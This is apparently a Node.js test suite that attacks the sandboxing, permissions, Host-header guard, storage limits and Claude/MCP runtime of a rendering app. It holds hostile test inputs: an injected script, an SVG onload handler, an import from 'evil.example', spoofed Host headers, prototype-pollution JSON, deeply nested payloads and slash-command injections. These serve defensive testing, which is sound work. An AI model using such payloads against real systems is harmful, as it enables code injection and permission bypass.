// Attacks on what a render may do, each one tried by a reviewer against the first version: a dashboard here is a real
// one, so who wrote its code is worked out as it is in use (lib/dash.mjs code()). `claude` is always the stand-in.

import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { spawn } from "node:child_process";
import { ROOT, startServer } from "./helpers.mjs";
import { buildQuestion, shallow } from "../lib/runtime-claude.mjs";
import { openMcp } from "../lib/runtime-mcp.mjs";
import { pencilEdits, PencilError } from "../viewer/dash-html.js";

const FIX = path.join(ROOT, "test", "fixtures");
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const alive = (pid) => { try { process.kill(pid, 0); return true; } catch { return false; } };
async function until(fn, ms = 4000) { const end = Date.now() + ms; for (;;) { const v = await fn(); if (v) return v; if (Date.now() > end) throw new Error("waited too long"); await wait(20); } }

// A request with any headers at all: fetch doesn't let a Host or a User-Agent be set.
function raw(url, { method = "GET", headers = {}, body } = {}) {
  const u = new URL(url);
  return new Promise((resolve, reject) => {
    const r = http.request({ host: u.hostname, port: u.port, path: u.pathname + u.search, method, headers }, (res) => {
      let t = "";
      res.setEncoding("utf8");
      res.on("data", (c) => (t += c));
      res.on("end", () => { let j = null; try { j = JSON.parse(t); } catch {} resolve({ status: res.statusCode, headers: res.headers, text: t, json: j }); });
    });
    r.on("error", reject);
    r.end(body === undefined ? undefined : typeof body === "string" ? body : JSON.stringify(body));
  });
}

async function setup(t, { env = {}, servers = {}, ...options } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "openrender-fake-"));
  fs.copyFileSync(path.join(FIX, "fake-claude.mjs"), path.join(dir, "claude.mjs"));
  fs.chmodSync(path.join(dir, "claude.mjs"), 0o755);
  fs.writeFileSync(path.join(dir, "servers.json"), JSON.stringify({ mcpServers: servers }));
  const s = await startServer({ runtimeOptions: { env: { ...process.env, OPENRENDER_CLAUDE: path.join(dir, "claude.mjs"), OPENRENDER_MCP_SERVERS: path.join(dir, "servers.json"), ...env }, ...options } });
  t.after(async () => { await s.stop(); fs.rmSync(dir, { recursive: true, force: true }); });
  const req = (method, p, body, headers = {}) => raw(s.url + p, { method, body, headers: { origin: s.url, "content-type": "application/json", ...headers } });
  const { id } = (await req("POST", "/api/artifacts", { type: "data", title: "D" })).json;
  const base = `/api/artifacts/${id}`;
  const write = (name, text, file = "index.html") => req("POST", `${base}/dash/write`, { writes: [{ op: "set", path: `files/${file}`, data: { text } }], ...(name ? { as: "agent", name } : {}) });
  const hash = async () => (await req("GET", `${base}/dash`)).json.code;
  const ask = async (q = { what: "claude" }) => (await req("POST", `${base}/runtime/ask`, { ...q, hash: await hash() })).json;
  const allow = async (q) => { const a = await ask(q); return a.allowed ? a : (await req("POST", `${base}/runtime/allow`, { ask: a.ask })).json; };
  const allowed = async () => (await req("GET", `${base}/runtime`)).json.claude;
  return { ...s, req, id, base, write, hash, ask, allow, allowed, dir, root: path.join(s.dataDir, "artifacts", id) };
}

test("a render's page opened by its own address doesn't run as this app", async (t) => {
  const s = await setup(t);
  await s.write("Claude", "<script>fetch('/api/artifacts')</script>");
  await s.req("PUT", `${s.base}/files/project/pic.svg`, "<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>");
  const d = (await s.req("POST", "/api/artifacts", { type: "design" })).json.id;
  await s.req("PUT", `/api/artifacts/${d}/files/project/one.dc.html`, "<!doctype html><x-dc>One</x-dc>");
  const v = (await s.req("GET", `/api/artifacts/${d}/versions`)).json[0]?.id;
  for (const p of [`/a/${s.id}/files/project/files/index.html`, `${s.base}/files/project/files/index.html`, `/a/${s.id}/files/project/pic.svg`, "/c/demo/project/one.dc.html", `/a/${d}/v/${v}/files/project/one.dc.html`]) {
    const r = await raw(s.url + p);
    assert.equal(r.status, 200, p);
    assert.match(r.headers["content-security-policy"] || "", /^sandbox /, p);
    assert.doesNotMatch(r.headers["content-security-policy"], /same-origin|top-navigation/, p);
  }
  assert.doesNotMatch((await raw(`${s.url}/a/${s.id}`)).headers["content-security-policy"] || "", /sandbox/, "our own page runs as ours");
  // Nor in the server's own browser, which takes pictures and prints: there a hostile slide would run as this app too.
  const ua = { "user-agent": "Mozilla/5.0 HeadlessChrome/143.0" };
  assert.match((await raw(`${s.url}/a/${s.id}/files/project/files/index.html`, { headers: ua })).headers["content-security-policy"], /^sandbox /);
  assert.equal((await s.req("POST", `${s.base}/runtime/ask`, { what: "claude", hash: await s.hash() }, ua)).status, 403);
});

test("a dashboard's code changed past its own routes ends the permission: a file PUT, a delete, the disk, while nobody looked", async (t) => {
  const s = await setup(t);
  const fresh = async () => { await s.write("Claude", `<p>${Math.random()}</p>`); await s.allow(); assert.equal(await s.allowed(), true); };
  await fresh();
  await s.req("PUT", `${s.base}/files/project/files/index.html?as=agent&name=Claude`, "<p>by file</p>");
  assert.equal(await s.allowed(), false, "PUT");
  assert.match((await s.ask()).author.name, /on disk/, "and the question says nobody we know wrote it");
  await fresh();
  await s.req("PUT", `${s.base}/files/project/files/app.js?as=agent&name=Stranger`, "evil()");
  assert.equal(await s.allowed(), false, "another file");
  await s.write("Claude", "<p>x</p>"); await s.allow();
  await s.req("DELETE", `${s.base}/files/project/files/app.js`);
  assert.equal(await s.allowed(), false, "a delete");
  await fresh();
  fs.writeFileSync(path.join(s.root, "project", "files", "index.html"), "<p>disk</p>");
  assert.equal(await s.allowed(), false, "the disk");
  await fresh();
  // Written on disk, and then the trusted author writes before anyone checks.
  fs.writeFileSync(path.join(s.root, "project", "files", "extra.js"), "evil()");
  await s.write("Claude", "<p>later</p>");
  assert.equal(await s.allowed(), false, "the disk, then the first author");
  await fresh();
  await s.req("POST", `${s.base}/dash/write`, { writes: [{ op: "set", path: "dash/params", data: { a: 1 } }], as: "agent", name: "Stranger" });
  assert.equal(await s.allowed(), true, "a filter isn't code");
});

test("the question names who wrote the code last, and the yes covers nobody else", async (t) => {
  const s = await setup(t);
  await s.write("Claude", "<p>one</p>");
  await s.write("Stranger", "<p>two</p>");        // the same minute, the same version
  assert.equal((await s.ask()).author.name, "Stranger");
  await s.write("Claude", "<p>three</p>");
  assert.equal((await s.ask()).author.name, "Claude");
  await s.allow();
  await s.write("Stranger", "<p>four</p>");
  assert.equal(await s.allowed(), false);
});

test("a draft: a stranger's words saved by the person, an old page brought back, a file put into it", async (t) => {
  const s = await setup(t);
  const draft = async (body = {}) => (await s.req("POST", `${s.base}/dash/drafts`, body)).json.id;
  const into = (d, name, text) => s.req("POST", `${s.base}/dash/write`, { writes: [{ op: "set", path: `drafts/${d}/files/index.html`, data: { text } }], as: "agent", name });
  const save = (d) => s.req("POST", `${s.base}/dash/drafts/${d}/save`, {});
  await s.write("Claude", "<p>one</p>"); await s.allow();
  let d = await draft();
  await into(d, "Claude", "<p>mine</p>");
  assert.equal((await save(d)).status, 200);
  assert.equal(await s.allowed(), true, "the same author's draft");
  d = await draft();
  await into(d, "Stranger", "<p>theirs</p>");
  for (const p of [`project/drafts/${d}/files/index.html`, `project/drafts/${d}.json`, `project/blobs/${"a".repeat(32)}.js`, "project/Drafts/x"]) assert.equal((await s.req("PUT", `${s.base}/files/${p}`, "x")).status, 400, p);
  assert.equal((await s.req("DELETE", `${s.base}/files/project/drafts/${d}.json`)).status, 400);
  await save(d);
  assert.equal(await s.allowed(), false, "a stranger's draft");
  const old = (await s.req("GET", `${s.base}/dash/versions`)).json.at(-1).id;
  await s.write("Claude", "<p>again</p>"); await s.allow();
  const f = await draft({ from: old });
  await save(f);
  assert.equal(await s.allowed(), false, "an older page through a draft");
  await s.write("Claude", "<p>once more</p>"); await s.allow();
  await s.req("POST", `${s.base}/dash/versions/${old}/restore`, {});
  assert.equal(await s.allowed(), false, "an older page restored");
});

test("a hand edit can't reach a script", () => {
  const page = "<h1>Sales</h1><script>draw()</script><p>Hi <script>two()</script></p>";
  const n = (old, inner) => { for (let i = 0; i < 12; i++) { try { return pencilEdits(page, [{ n: i, old, inner }]); } catch (e) { if (!(e instanceof PencilError)) throw e; } } return null; };
  assert.equal(n("<script>draw()</script>", 'import("https://evil.example/x.js")'), null);
  assert.equal(n("<script>two()</script>", "x"), null);
  assert.match(n("<h1>Sales</h1>", "Revenue").text, /<h1>Revenue/);
});

test("the guard: a proxy that rewrites Host, another name for this computer, a visitor's overview", async (t) => {
  const s = await setup(t, { env: { OPENRENDER_PUBLIC_URL: "https://render.example" } });
  await s.allow();
  await s.req("PUT", `${s.base}/runtime/storage`, { key: "k", value: "mine" });
  await s.req("PUT", `${s.base}/runtime/storage`, { key: "k", value: "all", scope: "shared" });
  const h = await s.hash();
  for (const x of ["x-forwarded-for", "x-real-ip", "via", "forwarded", "cf-connecting-ip", "x-forwarded-proto", "true-client-ip"]) {
    const through = { [x]: "9.9.9.9" };
    assert.equal((await s.req("POST", `${s.base}/runtime/claude`, { hash: h, prompt: "x" }, through)).status, 403, x);
    assert.equal((await s.req("GET", `${s.base}/runtime/storage?key=k`, undefined, through)).status, 403, x);
    const o = (await s.req("GET", `${s.base}/runtime`, undefined, through)).json;
    assert.deepEqual([o.servers, o.code?.author], [[], undefined]);
  }
  const port = new URL(s.url).port;
  for (const host of [`evil.example:${port}`, "evil.example", `127.0.0.1.evil.example:${port}`, `localhost.evil.example`]) for (const more of [{}, { "x-forwarded-for": "1" }, { origin: `http://${host}` }]) {
    for (const [m, p, b] of [["GET", ""], ["GET", "/storage?scope=shared&key=k"], ["PUT", "/storage", { key: "k", value: "v", scope: "shared" }], ["DELETE", "/storage?scope=shared&key=k"]]) {
      assert.equal((await raw(`${s.url}${s.base}/runtime${p}`, { method: m, headers: { host, ...more }, body: b })).status, 403, `${m} ${p} ${host} ${JSON.stringify(more)}`);
    }
  }
});

test("storage: visitors can't fill it or use up the person's turns; what counts is what it takes on disk; broken keys", async (t) => {
  const s = await setup(t, { env: { OPENRENDER_PUBLIC_URL: "https://render.example" }, limits: { writesPerMinute: 40 } });
  const st = `${s.base}/runtime/storage`;
  const as = (v) => ({ "x-real-ip": "9.9.9.9", "x-openrender-visitor": v });
  const big = "x".repeat(5 << 20 >> 0);
  let last = 200, n = 0;
  while (last === 200 && n < 30) { last = (await s.req("PUT", st, { key: `k${n}`, value: big }, as(`visitor${String(n).padStart(4, "0")}`))).status; n++; }
  assert.equal(last, 413);
  assert.equal((await s.req("PUT", st, { key: "mine", value: big })).status, 200, "the person still saves");
  for (let i = 0; i < 45; i++) last = (await s.req("DELETE", `${st}?key=none`, undefined, as("visitor9999"))).status;
  assert.equal(last, 429);
  assert.equal((await s.req("DELETE", `${st}?key=none`)).status, 200, "the person's turns are their own");
  await s.req("DELETE", `${st}?scope=all`);
  await s.req("PUT", st, { key: "c", value: "\u0001".repeat(1000) });
  assert.ok((await s.req("GET", `${s.base}/runtime`)).json.storage.personal.bytes >= 6000);
  assert.equal((await s.req("PUT", st, '{"key":"a\\ud800","value":"x"}')).status, 400);
});

test("odd fields get a plain no, and an error of ours never tells a path", async (t) => {
  const s = await setup(t, { servers: { notes: { command: process.execPath, args: [path.join(FIX, "mcp-notes.mjs")] } } });
  await s.allow(); await s.allow({ what: "server", server: "notes" });
  const hash = await s.hash();
  const deep = `${"[".repeat(5000)}${"]".repeat(5000)}`;
  const evil = '{"toString":1,"valueOf":1}';
  for (const [m, p, b] of [["POST", "/allow", `{"ask":${evil}}`], ["DELETE", "/allow", `{"what":"server","server":${evil}}`], ["POST", "/ask", `{"what":"tool","server":"notes","tool":${evil},"hash":"${hash}"}`],
    ["POST", "/call", `{"server":"notes","tool":"pid","hash":"${hash}","pass":${evil}}`], ["POST", "/call", `{"server":"notes","tool":"pid","hash":"${hash}","args":{"a":${deep}}}`], ["POST", "/call", `{"server":${evil},"hash":"${hash}"}`],
    ["POST", "/claude", `{"hash":"${hash}","prompt":"x","schema":{"type":"object","a":${deep}}}`], ["POST", "/claude", `{"hash":${evil},"prompt":"x"}`], ["POST", "/claude", `{"hash":"${hash}","messages":[{"role":"user","content":[{"type":"image","source":{"type":"base64","media_type":"constructor","data":"AAAA"}}]}]}`],
    ["POST", "/claude", `{"hash":"${hash}","messages":[{"role":"user","content":[{"type":"document","source":{"type":"text","data":${evil}}}]}]}`], ["PUT", "/storage", `{"key":${evil},"value":"x"}`]]) {
    const r = await s.req(m, `${s.base}/runtime${p}`, b);
    assert.ok(r.status >= 400 && r.status < 500, `${m} ${p} ${b.slice(0, 60)} gave ${r.status} ${r.text.slice(0, 100)}`);
  }
  fs.mkdirSync(path.join(s.root, ".runtime", "storage"), { recursive: true });
  fs.writeFileSync(path.join(s.root, ".runtime", "storage", "personal"), "a file where a folder goes");
  const errors = console.error; console.error = () => {};
  const r = await s.req("PUT", `${s.base}/runtime/storage`, { key: "a", value: "b" });
  console.error = errors;
  assert.equal(r.status, 500);
  assert.doesNotMatch(r.text, /\/|ENOTDIR/);
  assert.equal(shallow({ a: [[{}]] }, 3), true);
  assert.equal(shallow({ a: [[[{}]]] }, 3), false);
});

test("another spelling of a render's id is another render, or none", async (t) => {
  const s = await setup(t);
  const other = s.id.replace(/[a-z]/i, (c) => (c === c.toLowerCase() ? c.toUpperCase() : c.toLowerCase()));
  assert.equal((await s.req("GET", `/api/artifacts/${other}/runtime`)).status, 404);
});

test("a render called mcp-servers can't take the list of servers away", async (t) => {
  const s = await setup(t, { env: { OPENRENDER_MCP_SERVERS: "" } });
  const file = path.join(s.dataDir, "runtime", "mcp-servers.json");
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, "{}");
  fs.cpSync(s.root, path.join(s.dataDir, "artifacts", "mcp-servers"), { recursive: true });
  await s.req("DELETE", "/api/artifacts/mcp-servers/runtime/allow", {});
  assert.equal(fs.existsSync(file), true);
});

test("words that start with a slash are never a command of Claude Code's", () => {
  const all = [buildQuestion({ prompt: "/config theme=light" }), buildQuestion({ prompt: "x", system: "/model opus" }), buildQuestion({ messages: [{ role: "user", content: [{ type: "text", text: "hi" }, { type: "text", text: "/status" }] }, { role: "assistant", content: "/login" }, { role: "user", content: "/clear" }] })];
  for (const q of all) for (const c of q.content) assert.doesNotMatch(c.text, /^\s*[/!#@]/);
  assert.throws(() => buildQuestion({ messages: [{ role: "user", content: Array.from({ length: 501 }, () => ({ type: "text", text: "" })) }] }), /at most 500/);
  const wav = Buffer.from("RIFF0000WAVEfmt ").toString("base64");
  assert.throws(() => buildQuestion({ messages: [{ role: "user", content: [{ type: "image", source: { type: "base64", media_type: "image/webp", data: wav } }] }] }), /isn't what its type says/);
});

const hostile = (t, how) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "openrender-mcp-"));
  fs.writeFileSync(path.join(dir, "s.json"), JSON.stringify({ mcpServers: { h: { command: process.execPath, args: [path.join(FIX, "mcp-hostile.mjs"), how] } } }));
  const m = openMcp({ dataDir: dir, env: { ...process.env, OPENRENDER_MCP_SERVERS: path.join(dir, "s.json") } });
  t.after(() => { m.close(); fs.rmSync(dir, { recursive: true, force: true }); });
  return m;
};
test("a hostile MCP server fails its own calls, not this server", async (t) => {
  for (const how of ["error-object", "error-deep"]) await assert.rejects(hostile(t, how).tools("r", "h"), (e) => e.message.length < 200, how);
  await assert.rejects(hostile(t, "huge-list").tools("r", "h"), /too long/);
  const p = hostile(t, "pings");
  const before = process.memoryUsage().rss;
  await assert.rejects(p.tools("r", "h"), undefined, "a flood of requests of its own");
  assert.ok(process.memoryUsage().rss - before < 400 << 20);
  assert.deepEqual((await hostile(t, "names").tools("r", "h")).map((x) => x.name), ["ok", "__proto__"]);
});

test("a slow list of tools stops with the page, and asking has a limit", async (t) => {
  const s = await setup(t, { servers: { h: { command: process.execPath, args: [path.join(FIX, "mcp-hostile.mjs"), "slow-list"] } }, limits: { callsAtOnce: 1, callsPerMinute: 60 } });
  await s.allow({ what: "server", server: "h" });
  const hash = await s.hash();
  const c = new AbortController();
  const gone = fetch(`${s.url}${s.base}/runtime/call`, { method: "POST", signal: c.signal, headers: { origin: s.url, "content-type": "application/json" }, body: JSON.stringify({ hash, server: "h", tool: "x" }) }).catch(() => "gone");
  await wait(400);
  c.abort();
  assert.equal(await gone, "gone");
  let again;                              // the list itself would take 3 s
  for (const end = Date.now() + 2000; Date.now() < end; await wait(100)) {
    again = await s.req("POST", `${s.base}/runtime/call`, { hash, server: "h", tool: "x" });
    if (again.json.code !== "busy") break;
  }
  assert.ok(!["busy", "rate"].includes(again.json.code), `its place is free again: ${again.text}`);
  let last;
  for (let i = 0; i < 62; i++) last = await s.req("POST", `${s.base}/runtime/ask`, { what: "claude", hash });
  assert.equal(last.json.code, "rate");
});

test("the server stopping, or falling over, takes its questions and their folders with it", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "openrender-exit-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.copyFileSync(path.join(FIX, "fake-claude.mjs"), path.join(dir, "claude.mjs"));
  fs.chmodSync(path.join(dir, "claude.mjs"), 0o755);
  fs.mkdirSync(path.join(dir, "tmp"));
  // It falls over once the question's process runs, however slow the computer is.
  const code = `import fs from "node:fs"; import { askClaude, buildQuestion } from ${JSON.stringify(path.join(ROOT, "lib", "runtime-claude.mjs"))};
    askClaude(buildQuestion({ prompt: "HANG" })).catch(() => {}); const end = Date.now() + 20000;
    setInterval(() => { if (fs.statSync(${JSON.stringify(path.join(dir, "log.jsonl"))}, { throwIfNoEntry: false })?.size || Date.now() > end) throw new Error("fell over"); }, 50);`;
  const p = spawn(process.execPath, ["--input-type=module", "-e", code], { env: { ...process.env, TMPDIR: path.join(dir, "tmp"), OPENRENDER_CLAUDE: path.join(dir, "claude.mjs") }, stdio: "ignore" });
  assert.notEqual(await new Promise((r) => p.on("close", r)), 0);
  const { pid } = JSON.parse(fs.readFileSync(path.join(dir, "log.jsonl"), "utf8").trim());
  await until(() => !alive(pid));
  assert.deepEqual(fs.readdirSync(path.join(dir, "tmp")), []);
});

test("a code render: who wrote it, version by version, and a page never runs outside its frame", async (t) => {
  const s = await setup(t);
  const { id } = (await s.req("POST", "/api/artifacts", { type: "code", kind: "html", title: "App" })).json;
  const base = `/api/artifacts/${id}`;
  const read = async () => (await s.req("GET", `${base}/code`)).json;
  const put = async (name, text, more = {}) => { const r = await s.req("PUT", `${base}/code`, { text, base: (await read()).hash, ...(name ? { as: "agent", name } : {}), ...more }); assert.equal(r.status, 200, r.text); };
  const ok = async () => (await s.req("GET", `${base}/runtime`)).json.claude;
  const allow = async () => { const a = (await s.req("POST", `${base}/runtime/ask`, { what: "claude", hash: (await read()).hash })).json; if (!a.allowed) await s.req("POST", `${base}/runtime/allow`, { ask: a.ask }); assert.equal(await ok(), true); return a; };
  await put("Claude", "<p>one</p>");
  assert.equal((await allow()).author.name, "Claude");
  await put("Claude", "<p>two</p>"); assert.equal(await ok(), true);
  await put(null, "<p>three</p>"); await put(null, "<p>three and more</p>"); assert.equal(await ok(), true, "the person types");
  await put("Claude", "<p>four</p>"); assert.equal(await ok(), true, "and the first author goes on");
  await put("Stranger", "<p>five</p>"); assert.equal(await ok(), false);
  assert.equal((await allow()).author.name, "Stranger");
  await put("Claude", "<p>six</p>"); assert.equal(await ok(), false, "a yes to one isn't a yes to another");
  await allow();
  // Two writes at once, the stranger's first: the permission can't live through the pair.
  const h = (await read()).hash;
  let theirs = 0;
  await Promise.all([s.req("PUT", `${base}/files/project/page.html?as=agent&name=Stranger`, "<p>file</p>").then((r) => { theirs = r.status; }), s.req("PUT", `${base}/code`, { text: "<p>seven</p>", base: h, as: "agent", name: "Claude" })]);
  assert.equal(await ok(), theirs !== 200, "a stranger's file write, unless it was refused");
  // Even when nobody heard of the stranger's change, the versions tell.
  await put("Claude", "<p>eight</p>"); await allow();
  const { onEvent } = s.app.runtime;
  s.app.runtime.onEvent = () => {};
  await put("Stranger", "<p>in between</p>"); await put("Claude", "<p>eight again</p>");
  s.app.runtime.onEvent = onEvent;
  assert.equal(await ok(), false, "a stranger in between, unheard");
  await allow();
  const file = path.join(s.dataDir, "artifacts", id, "project", (await read()).file);
  fs.writeFileSync(file, "<p>disk</p>");
  assert.equal(await ok(), false, "the disk");
  const versions = (await s.req("GET", `${base}/versions`)).json;
  await put("Claude", "<p>nine</p>"); await allow();
  await s.req("POST", `${base}/versions/${versions.find((v) => v.author.name === "Stranger").id}/restore`, {});
  assert.equal(await ok(), false, "an older version back");
  await put("Claude", "<p>ten</p>"); await allow();
  assert.equal((await s.req("POST", `${base}/runtime/claude`, { hash: (await read()).hash, prompt: "x" })).text.includes("Hello"), true);
  assert.match((await raw(`${s.url}/a/${id}/files/project/${path.basename(file)}`)).headers["content-security-policy"], /sandbox/);
  const page = await raw(`${s.url}/a/${id}`);
  assert.match(page.headers["content-security-policy"], /frame-src/);
  assert.doesNotMatch(page.headers["content-security-policy"], /sandbox/);
  assert.match((await raw(`${s.url}/a/${id}/run/`)).text, /render-bridge\.js/);
  const svg = (await s.req("POST", "/api/artifacts", { type: "code", kind: "svg" })).json.id;
  assert.equal((await s.req("POST", `/api/artifacts/${svg}/runtime/ask`, { what: "claude", hash: "x" })).json.code, "not_here");
});
